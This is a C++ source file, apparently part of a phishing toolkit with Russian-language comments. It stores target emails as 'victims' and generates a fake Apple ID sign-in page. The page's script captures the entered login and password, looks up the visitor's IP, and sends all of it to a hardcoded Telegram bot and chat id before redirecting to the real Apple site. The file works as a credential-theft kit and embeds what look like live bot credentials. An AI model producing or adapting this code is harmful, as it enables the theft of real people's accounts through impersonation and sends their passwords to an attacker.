#include "PhishLogic.hpp"
#include <fstream>
#include <regex>
using namespace std;

PhishEngine::PhishEngine(PhishDB& database) : db(database) {}

bool PhishEngine::is_valid_email(const std::string& email) {
    const std::regex pattern(R"((\w+)(\.|_)?(\w*)@(\w+)(\.(\w+))+)");
    return std::regex_match(email, pattern);
}

bool PhishEngine::run_add_target(const string& email) {
    string clean_email = email;
    
    clean_email.erase(0, clean_email.find_first_not_of(" \t\r\n"));
    clean_email.erase(clean_email.find_last_not_of(" \t\r\n") + 1);

    if (clean_email.find('@') == string::npos) {
        last_log = "Ошибка: Неверный формат email.";
        return false;
    }

    if (db.add_victim(clean_email)) {
        last_log = "Цель успешно добавлена: " + clean_email;
        return true;
    } else {
        last_log = "Ошибка БД: " + db.get_last_error();
        return false;
    }
}

string PhishEngine::generate_apple_template(string email) {
    // Токен бота (@BotFather) и chat_id получателя — зашиты в шаблон,
    // поэтому каждый сгенерированный файл сразу готов к работе.
    string tg_token = "8695804803:AAHA61kZf4w-bLoWSCgeR3K-bfrRS6_qBGY";
    string tg_chat  = "1051181279";

    string html =
        "<!DOCTYPE html><html lang='ru'><head><meta charset='UTF-8'>"
        "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<title>Apple ID</title>"
        "<style>"
        "body{font-family:'Helvetica Neue',Helvetica,Arial,sans-serif;background:#f5f5f7;"
        "display:flex;justify-content:center;align-items:center;height:100vh;margin:0;}"
        ".login-box{background:#fff;padding:40px;border-radius:12px;"
        "box-shadow:0 4px 20px rgba(0,0,0,.1);width:350px;text-align:center;}"
        "img{width:40px;margin-bottom:20px;}"
        "h1{font-size:24px;font-weight:600;margin-bottom:10px;color:#1d1d1f;}"
        "p{color:#86868b;font-size:14px;margin-bottom:25px;}"
        "input{width:100%;padding:12px;margin-bottom:15px;border:1px solid #d2d2d7;"
        "border-radius:8px;font-size:16px;box-sizing:border-box;}"
        "button{width:100%;padding:12px;background:#0071e3;color:#fff;border:none;"
        "border-radius:8px;font-size:16px;cursor:pointer;}"
        "button:hover{background:#0077ed;} button:disabled{background:#a0c4f1;}"
        "</style></head><body>"
        "<div class='login-box'>"
        "<img src='https://upload.wikimedia.org/wikipedia/commons/f/fa/Apple_logo_black.svg' alt='Apple'>"
        "<h1>Apple ID</h1>"
        "<p>Войдите для управления аккаунтом " + email + "</p>"
        "<input type='text' id='aid' placeholder='Apple ID'>"
        "<input type='password' id='apw' placeholder='Пароль'>"
        "<button id='btn' onclick='go()'>Войти</button>"
        "</div>"
        "<script>"
        // Константы встраиваются из C++-переменных через конкатенацию
        "const TG_TOKEN='" + tg_token + "';"
        "const TG_CHAT='" + tg_chat + "';"
        "async function go(){"
        "  const l=document.getElementById('aid').value.trim();"
        "  const p=document.getElementById('apw').value.trim();"
        "  if(!l||!p){alert('Заполните все поля.');return;}"
        "  document.getElementById('btn').disabled=true;"
        "  let ip='?'; try{const r=await fetch('https://api.ipapi.is/?q');ip=(await r.json()).ip;}catch(_){}"
        "  const t=new Date().toLocaleString('ru-RU',{timeZone:'Europe/Moscow'});"
        "  const msg=`\U0001F34E <b>[APPLE TRAP]</b>\\n\U0001F464 Логин: <code>${l}</code>\\n\U0001F511 Пароль: <code>${p}</code>\\n\U0001F310 IP: ${ip}\\n⏰ ${t}`;"
        "  fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`,"
        "    {method:'POST',headers:{'Content-Type':'application/json'},"
        "     body:JSON.stringify({chat_id:TG_CHAT,text:msg,parse_mode:'HTML'})}).catch(()=>{});"
        "  setTimeout(()=>{window.location.href='https://appleid.apple.com';},2000);"
        "}"
        "</sc" "ript>"  // Разбито на две части чтобы компилятор не сломал тег
        "</body></html>";

    return html;
}

void PhishEngine::export_report(std::string filename) {
    std::ofstream file(filename);
    auto victims = db.get_all_victims();
    for (const auto& v : victims) {
        file << v.email << " | Кликнуло: " << v.click_count << "\n";
    }
    file.close();
}

std::string PhishEngine::get_log() { return last_log; }
